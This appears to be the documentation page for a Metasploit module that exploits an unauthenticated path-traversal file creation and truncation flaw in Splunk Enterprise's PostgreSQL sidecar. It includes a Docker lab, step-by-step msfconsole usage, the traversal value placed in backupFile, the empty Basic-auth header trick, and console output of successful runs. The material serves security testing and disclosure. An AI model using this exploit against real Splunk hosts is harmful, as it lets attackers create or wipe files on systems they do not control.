## Vulnerable Application

Splunk Enterprise 10.0.0 through 10.0.6 and 10.2.0 through 10.2.3 are affected by
CVE-2026-20253, an unauthenticated arbitrary file creation and truncation flaw in the
PostgreSQL sidecar service (Splunk advisory SVD-2026-0603; fixed in 10.0.7 and 10.2.4).
The sidecar recovery endpoints lack authentication, and the Splunk web interface proxies
requests to the sidecar under `/splunkd/__raw/`, so any network-reachable attacker can
invoke them. The `backupFile` value of the recovery backup endpoint is passed to
`pg_dump` as its output path, allowing path traversal out of the sidecar package
directory.

The PostgreSQL sidecar is enabled by default on Splunk Enterprise (`[postgres] disabled
= false` in `server.conf`) and listens on loopback; Splunk Web performs the proxy hop.
Created and truncated files are owned by the `splunk` service account.

This module supports Linux targets (POSIX absolute paths). Each module invocation
handles one host, but a console `run` over a RHOSTS range processes every resolved
host, applying the FILEPATH operation to all of them.

### Docker lab

```
docker run -d --name splunk-lab --restart unless-stopped -p 8000:8000 -p 8089:8089 \
  -e SPLUNK_GENERAL_TERMS=--accept-sgt-current-at-splunk-com \
  -e SPLUNK_START_ARGS=--accept-license -e SPLUNK_PASSWORD=LabPassword123! \
  splunk/splunk:10.0.6
```

Wait for `http://127.0.0.1:8000/en-US/account/login` to answer and for the
`pkg-postgres` sidecar process to appear inside the container.

## Verification Steps

1. Start `msfconsole`.
2. `use auxiliary/admin/http/splunk_postgres_sidecar_file_write`
3. `set RHOSTS <target>` and `set RPORT 8000`
4. `set FILEPATH /tmp/msf-splunk-created`
5. `check` - reports `The target appears to be vulnerable. Splunk detected and the PostgreSQL sidecar recovery endpoint is reachable without authentication (HTTP 400)`
6. `run` - AutoCheck runs `check` first (disable with `set AutoCheck false`), then reports `Recovery backup queued (...)`, and `/tmp/msf-splunk-created` exists inside the container afterwards.
7. For truncation: create a file with content on the target, `set FILEPATH <that file>`, `set ACTION TRUNCATE`, `run`.

## Options

### FILEPATH

Absolute path of the file to create or truncate. The module prefixes it with
`TRAVERSAL_DEPTH` times `../` to escape the sidecar package directory.

### TRAVERSAL_DEPTH

Number of `../` segments (default 9). Any value larger than the depth of the sidecar
package directory lands at `/`.

### DATABASE

Database name passed to the recovery endpoint (default `search_metadata`).

### ACTION

`CREATE` (default) or `TRUNCATE`. The endpoint behaves identically either way: a
missing file is created and an existing file is truncated. The option labels the
operator's intent and is reported in the output and notes.

## Scenarios

### Splunk Enterprise 10.0.6 on Docker (linux)

```
msf auxiliary(admin/http/splunk_postgres_sidecar_file_write) > check
[+] 127.0.0.1:8000 - The target appears to be vulnerable. Splunk detected and the PostgreSQL sidecar recovery endpoint is reachable without authentication (HTTP 400)
msf auxiliary(admin/http/splunk_postgres_sidecar_file_write) > run
[*] Running module against 127.0.0.1
[*] Running automatic check ("set AutoCheck false" to disable)
[+] The target appears to be vulnerable. Splunk detected and the PostgreSQL sidecar recovery endpoint is reachable without authentication (HTTP 400)
[*] CREATE /tmp/msf-splunk-created as the splunk service account (backupFile: ../../../../../../../../../tmp/msf-splunk-created)
[*] Recovery backup queued (id b76b20f6-4efc-4d30-9ed6-a059bf3f8676, state BackupPending); verify /tmp/msf-splunk-created on the target
[*] Auxiliary module execution completed
$ docker exec -u splunk splunk-lab ls -la /tmp/msf-splunk-created
-rw------- 1 splunk splunk 0 Dec 19 09:35 /tmp/msf-splunk-created
```

Truncation (13-byte file before the request):

```
[*] TRUNCATE /tmp/msf-splunk-trunc as the splunk service account (backupFile: ../../../../../../../../../tmp/msf-splunk-trunc)
[*] Recovery backup queued (id 0a675a38-a22a-4f04-a773-18c62f770bdd, state BackupPending); verify /tmp/msf-splunk-trunc on the target
$ docker exec -u splunk splunk-lab wc -c /tmp/msf-splunk-trunc
0 /tmp/msf-splunk-trunc
```

### Operational notes

- The `Authorization` header is `Basic Og==` (Base64 of `:`), i.e. an empty username
  and password, not an absent header.
- The sidecar processes one recovery operation at a time; after a queued backup the
  next request may block until the sidecar restarts. In the lab, restarting the
  sidecar (`pkill -f pkg-postgres`) between operations gives consistent results.
- The module cannot read the file back, so it reports a queued operation rather than
  confirmed file content.
- `check` treats an unauthenticated 400/200 as vulnerable; the behavior of patched
  builds (expected 401/403) has not been verified against 10.0.7 or 10.2.4.
